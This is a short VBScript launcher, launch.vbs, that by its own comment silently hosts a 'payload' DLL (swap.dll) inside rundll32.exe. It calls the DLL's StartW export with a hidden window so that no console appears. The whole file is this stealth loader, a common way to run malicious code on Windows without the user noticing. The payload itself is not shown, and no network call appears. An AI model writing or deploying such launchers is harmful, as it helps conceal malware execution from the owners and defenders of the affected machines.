' launch.vbs - silently host the payload inside rundll32.exe (no console window)
Option Explicit
Dim fso, sh, base, dll
Set fso = CreateObject("Scripting.FileSystemObject")
Set sh  = CreateObject("WScript.Shell")
base = fso.GetParentFolderName(WScript.ScriptFullName)
dll  = base & "\swap.dll"
sh.CurrentDirectory = base
sh.Run "rundll32.exe """ & dll & """,StartW", 0, False